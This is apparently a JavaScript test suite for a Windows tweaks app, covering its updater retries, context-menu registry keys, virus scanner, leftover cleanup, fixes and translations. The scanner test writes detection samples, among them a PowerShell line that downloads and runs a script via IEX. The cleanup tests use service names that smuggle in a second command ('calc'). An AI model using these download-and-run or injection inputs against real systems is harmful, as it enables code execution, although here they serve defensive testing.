'use strict';
// Tests for 0.3.4 features: updater retries, right-click submenu, scan, leftovers, Windows problems, i18n coverage.
const fs = require('fs'), os = require('os'), path = require('path'), assert = require('assert'), crypto = require('crypto');
const updater = require('../lib/updater'), win = require('../lib/win'), shred = require('../lib/shred'), fdargs = require('../lib/fdargs');
const vscan = require('../lib/vscan'), lo = require('../lib/leftovers'), fixes = require('../lib/fixes');
const ok = (n) => console.log('ok  ' + n);
const body = (buf) => ({ ok: true, status: 200, headers: { get: () => String(buf.length) }, body: (async function* () { yield buf.subarray(0, 10); yield buf.subarray(10); })() });
(async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'wt2-'));
  // ---- updater ----
  const buf = crypto.randomBytes(5000), sha = crypto.createHash('sha256').update(buf).digest('hex');
  const rel = { url: 'x', name: 'Setup.exe', size: buf.length, sha256: sha };
  let calls = 0; const sleeps = [];
  const f = async () => { calls++; if (calls < 3) throw new Error('net'); return body(buf); };
  const file = await updater.download(rel, path.join(root, 'd1'), () => {}, { fetchFn: f, sleep: async (ms) => sleeps.push(ms) });
  assert.strictEqual(calls, 3); assert.deepStrictEqual(sleeps, [1000, 3000]); assert.strictEqual(fs.readFileSync(file).length, 5000); ok('download retries 3 times with backoff');
  let c2 = 0; await updater.download(rel, path.join(root, 'd1'), () => {}, { fetchFn: async () => { c2++; return body(buf); } }); assert.strictEqual(c2, 0); ok('existing file with the right hash is reused');
  await assert.rejects(updater.download({ ...rel, sha256: 'a'.repeat(64) }, path.join(root, 'd2'), () => {}, { fetchFn: async () => body(buf), sleep: async () => {} }), /Checksum mismatch/);
  assert.ok(!fs.existsSync(path.join(root, 'd2', 'Setup.exe')) && !fs.existsSync(path.join(root, 'd2', 'Setup.exe.part'))); ok('hash mismatch leaves no file');
  await assert.rejects(updater.download(rel, path.join(root, 'd3'), () => {}, { fetchFn: async () => ({ ok: false, status: 503 }), sleep: async () => {} }), /after 3 tries/); ok('http error ends with a clear message');
  const now = Date.now(); const S = (o) => ({ autoCheck: true, ...o });
  assert.ok(updater.shouldAuto(S({ updFreq: 'start' }), now)); assert.ok(!updater.shouldAuto(S({ updFreq: 'off' }), now));
  assert.ok(!updater.shouldAuto(S({ updFreq: 'daily', updLast: now - 3600e3 }), now)); assert.ok(updater.shouldAuto(S({ updFreq: 'daily', updLast: now - 25 * 3600e3 }), now));
  assert.ok(!updater.shouldAuto(S({ updFreq: 'weekly', updLast: now - 3 * 864e5 }), now)); assert.ok(!updater.shouldAuto({ autoCheck: false, updFreq: 'start' }, now)); ok('shouldAuto');
  const ex = (script) => (exe, args, o, cb) => { const r = script.shift(); setImmediate(() => cb(r === 0 ? null : Object.assign(new Error('e' + r), { code: r }), '', 'err' + r)); };
  assert.deepStrictEqual((await updater.install('C:\\a b\\S.exe', { execFile: ex([0]) })).via, 'powershell');
  assert.strictEqual((await updater.install('C:\\S.exe', { execFile: ex([3]) })).reason, 'cancelled');
  assert.strictEqual((await updater.install('C:\\S.exe', { execFile: ex([1, 0]) })).via, 'cmd');
  assert.strictEqual((await updater.install('C:\\S.exe', { execFile: ex([1, 1]), openPath: async () => '' })).via, 'open');
  const bl = await updater.installRetry('C:\\S.exe', { execFile: ex([1, 1, 1, 1]), openPath: async () => 'no' }, 2, async () => {}); assert.strictEqual(bl.reason, 'blocked'); assert.strictEqual(bl.rounds, 2);
  const cn = await updater.installRetry('C:\\S.exe', { execFile: ex([3]) }, 2, async () => {}); assert.strictEqual(cn.rounds, 1); ok('install: powershell, cancelled stops, cmd, openPath, retry rounds');
  // ---- fdargs ----
  const pa = fdargs.parse(['app.exe', '--scan-virus', 'C:\\x\\a.exe']); assert.deepStrictEqual(pa, [{ mode: 'scan', path: 'C:\\x\\a.exe' }]);
  assert.deepStrictEqual(fdargs.parse(['app.exe', '--scan-virus', '--evil']), []); ok('fdargs scan mode');
  // ---- ctxSet ----
  const cmds = []; const realRun = win.run, realWin = win.isWin; win.run = async (e, a) => { cmds.push([e, ...a].join(' ')); return { ok: true, out: '' }; }; win.isWin = true;
  const okSet = await shred.ctxSet(true, 'C:\\P\\app.exe', { title: 'B+ Windows Tweaks', force: 'F', wipe: 'W', scan: 'S' }); assert.ok(okSet);
  const all = cmds.join('\n');
  for (const k of ['BplusForceDelete', 'BplusSecureWipe']) assert.ok(new RegExp('delete .*' + k).test(all), 'old key removed ' + k);
  assert.ok(/BplusTweaks\\shell\\1force\\command \/ve \/d "C:\\P\\app.exe" --force-delete "%1"/.test(all)); assert.ok(/--scan-virus "%1"/.test(all)); assert.ok(/SubCommands/.test(all));
  cmds.length = 0; await shred.ctxSet(false, 'x', {}); assert.ok(/delete .*BplusTweaks \/f/.test(cmds.join('\n'))); win.run = realRun; win.isWin = realWin; ok('ctxSet: single sub-menu, old keys removed, off removes it');
  // ---- vscan ----
  const sd = path.join(root, 'scan'); fs.mkdirSync(sd);
  fs.writeFileSync(path.join(sd, 'eicar.com'), vscan.EICAR); fs.writeFileSync(path.join(sd, 'photo.jpg.exe'), 'MZ' + 'x'.repeat(100));
  fs.writeFileSync(path.join(sd, 'run.ps1'), 'powershell -enc AAAA; IEX (New-Object Net.WebClient).DownloadString("http://x")'); fs.writeFileSync(path.join(sd, 'readme.txt'), 'hello');
  const r = await vscan.scan(sd, {}); assert.ok(r.ok !== false); const names = (r.found || []).map((x) => path.basename(x.path || x.file || ''));
  for (const n of ['eicar.com', 'photo.jpg.exe', 'run.ps1']) assert.ok(names.includes(n), 'flagged ' + n + ' got ' + names); assert.ok(!names.includes('readme.txt'));
  const p7 = path.join(__dirname, '..', 'node_modules', '7zip-bin', 'win', 'x64', '7za.exe'); if (fs.existsSync(p7)) { const r7 = await vscan.scan(p7, {}); assert.ok(!(r7.found || []).some((x) => x.level === 'strong'), 'real PE not strong'); } ok('vscan samples flagged, clean file and real PE not');
  // ---- leftovers ----
  const env = { ProgramFiles: 'C:\\Program Files', LOCALAPPDATA: 'C:\\Users\\u\\AppData\\Local', APPDATA: 'C:\\Users\\u\\AppData\\Roaming', ProgramData: 'C:\\ProgramData', SystemRoot: 'C:\\Windows' };
  for (const bad of ['C:\\', 'C:\\Windows', 'C:\\Windows\\System32', 'C:\\Program Files', 'C:\\Program Files\\Common Files', 'C:\\Program Files\\Microsoft Office', 'C:\\Users\\u\\AppData\\Roaming', 'C:\\ProgramData\\Microsoft']) assert.ok(!lo.folderOk(bad, env), 'refuse ' + bad);
  for (const good of ['C:\\Program Files\\Acme', 'C:\\Users\\u\\AppData\\Local\\Acme', 'D:\\Games\\Acme']) assert.ok(lo.folderOk(good, env), 'allow ' + good);
  assert.strictEqual((await lo.scan({ name: 'App' }, { env, exists: () => true, readdir: () => [] })).ok, false); ok('leftovers: folderOk refusals, generic name refused');
  const tree = { 'C:\\Program Files': ['Acme', 'Other'], 'C:\\Users\\u\\AppData\\Local': ['Acme', 'Zed'], 'C:\\Users\\u\\AppData\\Roaming': ['Acme Corp'], 'C:\\Users\\u\\AppData\\Roaming\\Acme Corp': ['Acme Tool'] };
  const have = new Set(['C:\\Program Files\\Acme', 'C:\\Users\\u\\AppData\\Local\\Acme', 'C:\\Users\\u\\AppData\\Roaming\\Acme Corp\\Acme Tool', 'C:\\Program Files\\Other', 'C:\\Program Files']);
  const sc = await lo.scan({ name: 'Acme', publisher: 'Acme Corp', installLocation: 'C:\\Program Files\\Acme' }, { env, exists: (q) => have.has(q), readdir: (d) => { if (!tree[d]) throw new Error('x'); return tree[d]; },
    lnkList: async () => [{ p: 'C:\\Menu\\Acme.lnk', t: 'C:\\Program Files\\Acme\\acme.exe' }, { p: 'C:\\Menu\\Other.lnk', t: 'C:\\Program Files\\Other\\o.exe' }],
    regExists: async (k) => k === 'HKCU\\Software\\Acme', servicesList: async () => [{ Name: 'AcmeSvc', DisplayName: 'Acme Service', PathName: '"C:\\Program Files\\Acme\\svc.exe"' }, { Name: 'Evil;calc', DisplayName: 'Acme', PathName: 'C:\\Program Files\\Acme\\e.exe' }], tasksList: async () => [{ path: '\\', name: 'AcmeUpdate', exe: 'C:\\Program Files\\Acme\\u.exe' }, { path: '\\Microsoft\\Windows\\', name: 'AcmeMs', exe: 'C:\\Program Files\\Acme\\m.exe' }] });
  const kinds = sc.items.map((i) => i.kind + ':' + (i.path || i.key || i.name)).join(' | ');
  assert.ok(sc.items.some((i) => i.kind === 'folder' && i.basic) && sc.items.filter((i) => i.kind === 'appdata').length === 1 && sc.items.every((i) => i.kind !== 'appdata' || !i.basic), kinds);
  assert.strictEqual(sc.items.filter((i) => i.kind === 'shortcut').length, 1, kinds); assert.ok(!sc.items.some((i) => /Evil/.test(i.name || '')) && !sc.items.some((i) => i.name === 'AcmeMs'), kinds);
  assert.ok(sc.items.some((i) => i.kind === 'regkey') && sc.items.some((i) => i.kind === 'service') && sc.items.some((i) => i.kind === 'task'), kinds);
  const rc = []; const fr = async (e, a) => { rc.push([e, ...a].join(' ')); if (e === 'schtasks.exe' && a[0] === '/Query') return { ok: true, out: '<xml/>' }; return { ok: true, out: '' }; };
  const bk = path.join(root, 'bk'); const trashed = []; const items = [{ id: 'a', kind: 'regkey', key: 'HKCU\\Software\\Acme' }, { id: 'b', kind: 'service', name: 'AcmeSvc' }, { id: 'c', kind: 'task', tpath: '\\', name: 'AcmeUpdate' }, { id: 'd', kind: 'folder', path: 'C:\\Windows\\System32' }, { id: 'e', kind: 'regkey', key: 'HKLM\\Software\\Microsoft' }, { id: 'f', kind: 'service', name: 'x;calc' }];
  const cr = await lo.clean(items, bk, { run: fr, trash: async (q) => trashed.push(q), env });
  assert.strictEqual(cr.done, 3); assert.strictEqual(cr.failed, 3); assert.deepStrictEqual(trashed, []);
  assert.ok(rc.findIndex((x) => /reg.exe export HKCU\\Software\\Acme/.test(x)) < rc.findIndex((x) => /reg.exe delete HKCU\\Software\\Acme/.test(x)), 'export before delete');
  const ur = await lo.undo(bk, cr.ts, { run: fr }); assert.strictEqual(ur.restored, 3); assert.ok(rc.some((x) => /reg.exe import/.test(x)) && rc.some((x) => /schtasks.exe \/Create/.test(x))); assert.strictEqual(lo.lastBackup(bk), cr.ts); ok('leftovers: scan finds right items, refuses protected ones, backup before delete, undo');
  // psJson must wrap the script: a trailing foreach cannot be piped in Windows PowerShell (this broke sound, printer and Bluetooth checks in 0.3.5)
  { const cp = require('child_process'); const oe = cp.execFile; let seen = null; cp.execFile = (f, a, o, cb) => { seen = a; cb(null, '{"a":1}', ''); };
    delete require.cache[require.resolve('../lib/win')]; const w2 = require('../lib/win'); const j = await w2.psJson('foreach($n in 1){ [pscustomobject]@{a=$n} }', { force: true }); cp.execFile = oe; delete require.cache[require.resolve('../lib/win')];
    assert.deepStrictEqual(j, { a: 1 }); const cmd = seen[seen.length - 1]; assert.ok(/^& \{ foreach\(\$n in 1\)\{.*\n\} \| ConvertTo-Json/s.test(cmd), cmd); ok('psJson wraps the script in & { } before piping'); }
  // ---- fixes ----
  assert.strictEqual(fixes.list().length, 12);
  const ctx = { isAdmin: async () => false, ps: async () => ({ ok: true, err: '' }), psJson: async () => null, run: async () => ({ ok: true, out: '' }), env: {} };
  const g = await fixes.fix('wu', ctx); assert.strictEqual(g.needsAdmin, true); ok('fixes: admin gate');
  const cu = await fixes.check('audio', ctx); assert.ok(cu && cu.id === 'audio'); ok('fixes: check never throws');
  const log = []; const actx = { isAdmin: async () => true, run: async (e, a) => { log.push(e + ' ' + a.join(' ')); return { ok: true, out: '' }; }, ps: async (c) => { log.push('ps ' + c); return { ok: true, out: '', err: '' }; }, psJson: async () => null, env: { ProgramData: path.join(root, 'pd') } };
  const nr = await fixes.fix('netreset', actx); assert.ok(nr.ok && nr.after === 'reboot'); assert.ok(log.includes('netsh.exe winsock reset') && log.includes('netsh.exe int ip reset'));
  const ix = await fixes.fix('index', actx); assert.ok(ix.ok && log.some((l) => /Stop-Service -Name WSearch.*SetupCompletedSuccessfully -Value 0.*Start-Service/.test(l)));
  assert.strictEqual((await fixes.fix('netreset', { ...actx, isAdmin: async () => false })).needsAdmin, true); ok('fixes: network reset and index rebuild commands, admin gate');
  // ---- i18n coverage ----
  global.window = {}; require('../renderer/i18n.js'); const I = window.I18N; assert.strictEqual(Object.keys(I.en).length, Object.keys(I.ar).length);
  for (const k of Object.keys(I.en)) assert.ok(k in I.ar, 'ar missing ' + k); for (const k of Object.keys(I.ar)) assert.ok(k in I.en, 'en missing ' + k);
  const miss = []; for (const fn of fs.readdirSync(path.join(__dirname, '..', 'renderer')).filter((x) => x.endsWith('.js') && x !== 'i18n.js')) { const s = fs.readFileSync(path.join(__dirname, '..', 'renderer', fn), 'utf8'); for (const m of s.matchAll(/\bT\('(\w+)'\)/g)) if (!(m[1] in I.en && m[1] in I.ar)) miss.push(fn + ':' + m[1]); }
  assert.deepStrictEqual(miss, []);
  const dyn = []; for (const p of fixes.list()) for (const pre of ['pb_t_', 'pb_d_', 'pb_c_']) if (!(pre + p.id in I.ar)) dyn.push(pre + p.id);
  const src = fs.readFileSync(path.join(__dirname, '..', 'lib', 'fixes.js'), 'utf8'); for (const m of src.matchAll(/k: '(\w+)'/g)) if (!('pb_f_' + m[1] in I.ar) && !('pb_s_' + m[1] in I.ar)) dyn.push('pb_?_' + m[1]);
  const vs = fs.readFileSync(path.join(__dirname, '..', 'lib', 'vscan.js'), 'utf8'); for (const m of vs.matchAll(/id: '(\w+)'(?:, p: \{ k: '(\w+)')?/g)) { const key = 'vs_r_' + m[1] + (m[2] ? '_' + m[2] : ''); if (!(key in I.ar) && !['strong', 'medium', 'light'].includes(m[1])) dyn.push(key); }
  assert.deepStrictEqual(dyn, []); ok('i18n: ar/en match, all static and dynamic keys exist');
  console.log('RUN2 PASSED');
})().catch((e) => { console.error('FAIL', e); process.exit(1); });
